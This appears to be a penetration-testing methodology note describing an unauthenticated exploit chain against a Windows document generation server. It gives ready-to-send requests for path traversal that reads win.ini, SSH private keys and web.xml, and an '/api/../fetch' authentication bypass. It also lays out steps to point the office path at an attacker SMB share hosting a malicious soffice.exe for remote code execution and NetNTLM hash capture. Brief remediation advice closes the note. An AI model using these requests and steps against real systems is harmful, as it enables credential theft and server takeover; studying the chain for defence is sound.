# Document Generation Server — Path Traversal, Auth Bypass, and UNC Path RCE Chain

## Overview

Document generation servers (e.g., Tornado-based) on Windows: three-variant unauth chain.

1. **Arbitrary file read via traversal** — `/fetch?filename=` concatenates user filename onto `java.io.tmpdir` without sanitization.
2. **Auth bypass via raw URI vs normalized path** — auth filter uses `req.getRequestURI()` (raw), checks `/api/` prefix; `/api/../fetch` satisfies raw check (auth skipped), container normalizes to `/fetch`.
3. **UNC path injection into LibreOffice path config for RCE + NetNTLM hash capture** — office path settable to attacker UNC; `restartServer()` triggers reload of malicious `soffice.exe`.

Severity: **P1** — unauth RCE + cred capture on Windows.

---

## Indicators of Vulnerability

- Document gen server with `/fetch?filename=` endpoint
- GWT interface (`/webserverdownload/`, `gwt.js`)
- Default install no auth
- Windows server (UNC RCE requires SMB)
- Config UI with "office application location" / "LibreOffice path" field
- Versions ≤2.9.4 vulnerable; fixed 2.9.5

```bash
curl -si http://target.example.com:8080/fetch?filename=test
# 302 to /authenticate.jsp → auth enabled; test bypass
# 200 or 500 → no auth

curl -si "http://target.example.com:8080/fetch?filename=../../../../../Windows/win.ini"
curl -si "http://target.example.com:8080/api/../fetch?filename=../../../../../Windows/win.ini"
```

---

## Variant 1: Path Traversal File Read (`/fetch?filename=`)

Handler (`FetchTmp.doGet()`) concatenates:
```
filename = System.getProperty("java.io.tmpdir") + "/" + filename
```
No sanitization/canonicalization before file open + stream.

```http
GET /fetch?filename=../../../../../Windows/win.ini HTTP/1.1
Host: target.example.com:8080

GET /fetch?filename=../../../../../Users/Administrator/.ssh/id_rsa HTTP/1.1
Host: target.example.com:8080

GET /fetch?filename=../../webapps/ROOT/WEB-INF/web.xml HTTP/1.1
Host: target.example.com:8080

GET /fetch?filename=../../../../../etc/passwd HTTP/1.1
Host: target.example.com:8080
```

---

## Variant 2: Auth Bypass via Raw URI vs. Normalized Path

```java
boolean isRestCall = req.getRequestURI().startsWith("/api/");
if (isRestCall) {
    chain.doFilter(request, response);  // skip authentication
    return;
}
```

`getRequestURI()` returns raw, un-normalized URI. Container normalizes separately for routing.

```http
# Blocked:
GET /fetch?filename=../../../../../Windows/win.ini HTTP/1.1
# → HTTP 302 Location: /authenticate.jsp

# Bypass:
GET /api/../fetch?filename=../../../../../Windows/win.ini HTTP/1.1
# getRequestURI() = "/api/../fetch..." → startsWith("/api/") → TRUE → auth skipped
# Container resolves "/api/../fetch" → "/fetch" → file read succeeds
```

---

## Variant 3: UNC Path Injection for RCE + NetNTLM Hash Capture

```
Step 1: Compile malicious soffice.exe (Windows PE):
        void main() { WinExec("cmd.exe /C <payload>", SW_HIDE); }

Step 2: Build directory structure on attacker host:
        \\<attacker-ip>\myshare\LibreOffice\program\soffice.exe   (malicious)
        \\<attacker-ip>\myshare\LibreOffice\program\<expected-subdirs>\

Step 3: Start SMB server:
        python3 smbserver.py myshare /path/to/share/root

Step 4: Set office application path to attacker UNC via config UI or GWT RPC:
```

```http
POST /webserverdownload/configure HTTP/1.1
Host: target.example.com:8080
Content-Type: text/x-gwt-rpc; charset=utf-8
# [GWT RPC payload — modify office location field to: \\<attacker-ip>\myshare\LibreOffice]
```

```http
POST /webserverdownload/configure HTTP/1.1
Host: target.example.com:8080
Content-Type: text/x-gwt-rpc; charset=utf-8
# [GWT RPC payload invoking restartServer()]
# Server attempts to load soffice.exe from UNC path
# → SMB connection → NetNTLM hash captured
# → malicious soffice.exe executed → RCE
```

---

## Validation

```http
# 1. Confirm path traversal (no auth):
GET /fetch?filename=../../../../../Windows/win.ini HTTP/1.1
Host: target.example.com:8080
# Expected: 200 with win.ini contents

# 2. Confirm auth bypass:
GET /api/../fetch?filename=../../../../../Windows/win.ini HTTP/1.1
Host: target.example.com:8080
# Expected: 200 (not 302)

# 3. Template path traversal via render:
POST /webserverdownload/render HTTP/1.1
Host: target.example.com:8080
Content-Type: application/x-www-form-urlencoded
template=../secretfolder/secret.txt
```

---

## Key Takeaways

- **`getRequestURI()` must never be used for access control.** Returns raw URI. Use `getServletPath()` or `HttpServletRequest.getPathInfo()` (post-norm).
- **File-serving endpoints need strict canonicalization.** Use `File.getCanonicalPath()` + base verification. Allowlist extensions as defence-in-depth.
- **Windows path config fields must reject UNC.** Accepting `\\host\share\` = SSRF/RCE primitive.
- **GWT method exposure.** Methods like `restartServer()` without authz → destructive actions remotely triggerable.
- **UNC + restart = NTLM coercion.** Windows service directable to attacker UNC + restartable = NetNTLM coercion. SMB signing + outbound SMB firewall = mitigation.
